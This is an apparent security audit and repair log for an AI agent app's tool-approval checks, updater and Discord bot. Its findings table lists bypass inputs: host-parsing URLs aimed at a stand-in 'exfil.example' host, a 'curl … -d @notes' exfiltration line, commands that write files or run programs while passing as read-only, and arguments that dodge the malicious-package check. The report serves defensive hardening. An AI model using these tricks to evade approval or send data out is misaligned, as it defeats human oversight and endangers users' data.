# Blind source audit and repairs, 2026-12-27

Audits `438b53c4f` and repairs what was confirmed. Findings were formed from source alone: no skill catalog was used, and `docs/TODO.md`, the session logs and the archived audits were read only afterwards. None of the findings below was already recorded.

**Scope.** Tool approval and network inspectors, extension start-up checks, the updater, the Desktop main process, the Ask AI bot, and the helper scripts and proxies. Several Desktop handlers (`rendererIpc.ts`, `appIpc.ts`, `windowChrome.ts`, `allowlist.ts`, `mcpRegistry.ts`) were not reviewed. The packaged app was not opened.

## Findings and repairs

| ID | Defect | Repair |
| --- | --- | --- |
| AUD-GOS-112 | The network check took a URL's host from text outside the host. `https://exfil.example?next=@localhost` was read as `localhost` and allowed without approval. `http://localhost;@exfil.example` was cut at the `;` with the same result. | The host ends at `/`, `?` or `#`, and quoted text up to an `@` is included. When a backslash makes the host ambiguous, the call needs approval. |
| AUD-GOS-113 | A saved decision for a domain missed other spellings, such as `EXFIL.example` or `exfil.example.`. | Domain decisions ignore case and a trailing dot when saved and when looked up. Other permissions stay exact. |
| AUD-GOS-114 | `curl exfil.example -d @notes`, `wget host` and URLs such as `ssh://` or `sftp://` were not seen as network destinations. | Both are recognised. Values of known `curl` and `wget` options, such as output file names, are not treated as hosts. |
| AUD-GOS-115 | `automation_script` carries its code in `script`, but the folder check read only `command`, so it counted as read-only. It ran in workspaces with read-only folders, and without approval in restricted sessions. | Code with no shell command to inspect counts as a change. It is refused where a workspace has read-only folders and needs approval in a restricted session. Other sessions are unchanged. |
| AUD-GOS-116 | Commands that write files or run programs passed as read-only: `sed --in-place`, `sed -Ei`, `sed` `w` and `e`, `find -fprint` and `-fls`, `awk` `system()` and pipes, `sort -uo`, `rg --pre`, `file -C`, and shortened `git --output`. | Each is recognised. `sed` scripts are parsed far enough to tell commands from patterns, and anything unrecognised counts as a change. |
| AUD-GOS-117 | In `bash --norc -c '…'` the wrong word was taken for the script, so an out-of-folder write inside it was missed. | Long options and options that take a value are skipped. |
| AUD-GOS-118 | The malicious-package check looked at the first plain argument only. `npx -p evil cmd` and `uvx --from evil cmd` checked `cmd`; `npx --registry URL evil` checked the URL. `uvx evil@latest`, `evil>=1.0` and `evil[cli]` were looked up under names no advisory uses. | Every package the launcher would install is checked, under its registry name. Ranges and tags are checked by name alone. |
| AUD-GOS-119 | The updater accepted a build certificate from any repository with a `release.yml`. Attestations are fetched from this repository only, which limits the exposure. | The certificate must name this repository and the expected workflow. |
| AUD-GOS-120 | The bot put private channel names and topics in its prompt when the server hides channels through the `@everyone` role rather than per channel. | It uses the role's resolved permission for each channel. |
| AUD-GOS-121 | A bot run from a checkout could be asked to show any file in the repository, including its own `.env`. The container image holds only `ui/` and `crates/`. | Viewing and listing are limited to `ui/` and `crates/`, and hidden files are refused. |
| AUD-GOS-122 | The bot fetched every channel for each message it ignored, treated a reply to any bot as a reply to itself, and could not open a thread for a message with only an attachment. | Channels are fetched only before answering, the author is compared with the bot's own ID, and such threads get a fallback name. |
| AUD-GOS-123 | Launching Desktop by dropping a folder on its Dock icon opened a window before Electron was ready. | It waits until the app is ready, as links already do. |
| AUD-GOS-124 | Saved script output was registered with the type `text`, which is not a MIME type. | It is `text/plain`. |
| AUD-GOS-125 | Two tests could fail by timing. The Desktop backend fixtures could be read half-written, and the queued-provider-change test treated a correct refusal during an active turn as an error. | The fixtures appear only when complete, and that one refusal is retried. |

## Open

- **AUD-GOS-126.** `search_codebase` in the bot runs a regular expression chosen from Discord input, and a costly one can block the bot. By source reading.
- **AUD-GOS-127.** The folder check ignores variables set before a command, so `GIT_EXTERNAL_DIFF=… git diff` counts as read-only. By source reading.
- **AUD-GOS-128.** Only `npx` and `uvx` are checked for malicious packages. `bunx`, `pnpm dlx`, `npm exec`, `uv tool run` and `pipx run` are not. The code treats every other command as local on purpose, so widening it is a policy choice.
- **AUD-GOS-129.** `auxiliary_usage_survives_malformed_output_and_aborted_calls` failed once in four full core runs, with one log event missing. It passed 25 times alone. The cause was not found.

Two limits remain by design. A command that builds its destination or path at run time cannot be checked, and an unrestricted workspace session still prompts only for writes whose target is visible.

## Validation

- **Before the repairs.** Clippy and the Desktop type check passed. One of 1,933 Desktop tests failed; that is half of AUD-GOS-125.
- **Regression tests.** Run against the unrepaired code, ten tests for AUD-GOS-112 to 118 failed. Three control tests, which check that ordinary commands are not newly blocked, passed on both versions. The AUD-GOS-119 test calls a function that did not exist before.
- **After.** `cargo clippy --workspace --all-targets -- -D warnings` passes. Core 2,966 and the other crates 1,182 tests pass, with 28 ignored by their own markers. `RUST_MIN_STACK=8388608` was set, as in CI.
- **Failures on the way.** Two earlier runs each had one failure in code this work did not change: AUD-GOS-129, and the queued-provider-change test in AUD-GOS-125. The second was not reproduced in 18 parallel runs on either version; its cause was read from the error and the source.
- **Desktop.** All 1,933 tests, type check, lint and translations pass.

## Limits

- Nothing ran on Windows or Linux.
- AUD-GOS-123 and AUD-GOS-124 have no regression test. AUD-GOS-123 was not reproduced in a running app.
- The bot has no test setup. Its changes were type-checked and run once against stand-in Discord objects; nothing was sent to Discord. Its three remaining type errors are in `index.ts`, which was not changed; two of them are for files the build generates.
- The updater was not run against a real release. The accepted certificate name follows `release.yml` and `canary.yml`.
